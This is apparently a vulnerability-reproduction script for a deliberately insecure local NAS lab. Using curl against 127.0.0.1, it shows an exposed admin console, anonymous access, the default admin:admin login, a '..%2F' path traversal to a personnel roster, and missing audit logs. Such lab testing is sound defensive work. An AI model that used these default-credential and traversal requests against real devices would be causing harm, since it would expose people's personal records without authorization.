#!/usr/bin/env bash
# main（脆弱構成）で、作業所 NAS が作業所の外から届いてしまう状態を4つの観点で再現する。
# 127.0.0.1 の自分のラボにだけ実行すること。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-22020}"
DIRECT_PORT="${LAB_DIRECT_PORT:-22021}"
BASE_URL="http://127.0.0.1:${PORT}"
REMOTE_USER="branch_viewer"
REMOTE_PASS="lab-branch-view-2026"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for jusnity-site-nas-lab on ${BASE_URL}/healthz ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/healthz" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-site-nas-lab" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-site-nas-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

# HTTP ステータスと本文を取る（接続できなければ 000）
fetch() {
  local out="$1"; shift
  curl -s --path-as-is -o "$out" -w '%{http_code}' -m 5 "$@" || true
}

expect_200_with() {
  local label="$1" file="$2" code="$3" marker="$4"
  if [[ "$code" != "200" ]] || ! grep -qF "$marker" "$file"; then
    echo "FAIL: ${label}: expected 200 containing '${marker}', got ${code}" >&2
    exit 1
  fi
}

echo "=== [1] Exposure scope: NAS admin console and in-site LAN shares reachable from outside ==="
code="$(fetch "$TMP_DIR/direct_admin.json" "http://127.0.0.1:${DIRECT_PORT}/admin/config")"
expect_200_with "direct port ${DIRECT_PORT} /admin/config" "$TMP_DIR/direct_admin.json" "$code" "LAB-NAS-ADMIN-CONSOLE"
code="$(fetch "$TMP_DIR/edge_admin.json" "${BASE_URL}/admin/config")"
expect_200_with "edge /admin/config" "$TMP_DIR/edge_admin.json" "$code" "LAB-NAS-ADMIN-CONSOLE"
code="$(fetch "$TMP_DIR/edge_lan_roster.csv" "${BASE_URL}/lan/personnel/roster.csv")"
expect_200_with "edge /lan/personnel/roster.csv" "$TMP_DIR/edge_lan_roster.csv" "$code" "山田 太郎"
echo "REPRODUCED [1]: direct port ${DIRECT_PORT} and edge ${PORT} both reach the in-site admin console and LAN roster."

echo "=== [2] Remote authentication: guest access and default account accepted ==="
NONCE="repro-$(date +%s)-$$"
code="$(fetch "$TMP_DIR/anon.txt" "${BASE_URL}/remote/drawings/plan-A.txt?audit=${NONCE}")"
expect_200_with "anonymous /remote/drawings/plan-A.txt" "$TMP_DIR/anon.txt" "$code" "LAB-DRAWING-PLAN-A"
code="$(fetch "$TMP_DIR/default_admin.txt" -u "admin:admin" "${BASE_URL}/remote/drawings/plan-A.txt")"
expect_200_with "default admin:admin /remote/drawings/plan-A.txt" "$TMP_DIR/default_admin.txt" "$code" "LAB-DRAWING-PLAN-A"
python3 - "$TMP_DIR/edge_admin.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
ra = d.get("remote_access") or {}
if ra.get("require_auth") is not False or "admin" not in (d.get("accounts") or []):
    sys.exit(f"FAIL: expected require_auth=false and default admin account on main, got {d}")
PY
echo "REPRODUCED [2]: remote share answers without credentials, and the factory default admin:admin is still enabled."

echo "=== [3] Share boundary: roster folder reachable through the remote share ==="
code="$(fetch "$TMP_DIR/remote_root.json" -u "${REMOTE_USER}:${REMOTE_PASS}" "${BASE_URL}/remote/")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: /remote/ listing expected 200, got ${code}" >&2
  exit 1
fi
python3 - "$TMP_DIR/remote_root.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if "personnel" not in (d.get("shares") or []):
    sys.exit(f"FAIL: expected personnel folder to be listed in remote shares, got {d}")
PY
code="$(fetch "$TMP_DIR/remote_roster.csv" -u "${REMOTE_USER}:${REMOTE_PASS}" "${BASE_URL}/remote/personnel/roster.csv")"
expect_200_with "/remote/personnel/roster.csv" "$TMP_DIR/remote_roster.csv" "$code" "090-0000-0011"
code="$(fetch "$TMP_DIR/remote_contacts.csv" -u "${REMOTE_USER}:${REMOTE_PASS}" "${BASE_URL}/remote/personnel/emergency_contacts.csv")"
expect_200_with "/remote/personnel/emergency_contacts.csv" "$TMP_DIR/remote_contacts.csv" "$code" "090-0000-0021"
code="$(fetch "$TMP_DIR/traversal.csv" -u "${REMOTE_USER}:${REMOTE_PASS}" "${BASE_URL}/remote/drawings/..%2Fpersonnel%2Froster.csv")"
expect_200_with "/remote/drawings/..%2Fpersonnel%2Froster.csv" "$TMP_DIR/traversal.csv" "$code" "山田 太郎"
echo "REPRODUCED [3]: remote share exposes the whole volume (roster and emergency contacts), and '..' escapes the drawings share."

echo "=== [4] Access records: nothing is recorded for remote access ==="
log_files="$(docker compose exec -T nas python3 -c 'import os; print(sum(len(f) for _, _, f in os.walk("/var/log/lab_nas")))')"
if [[ "$log_files" != "0" ]]; then
  echo "FAIL: expected no audit files under /var/log/lab_nas on main, got ${log_files}" >&2
  exit 1
fi
docker compose logs --no-color nas edge > "$TMP_DIR/compose_logs.txt"
if grep -qF "$NONCE" "$TMP_DIR/compose_logs.txt"; then
  echo "FAIL: expected request ${NONCE} not to be recorded on main" >&2
  exit 1
fi
echo "REPRODUCED [4]: no audit file and no container log line records the remote request ${NONCE}."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
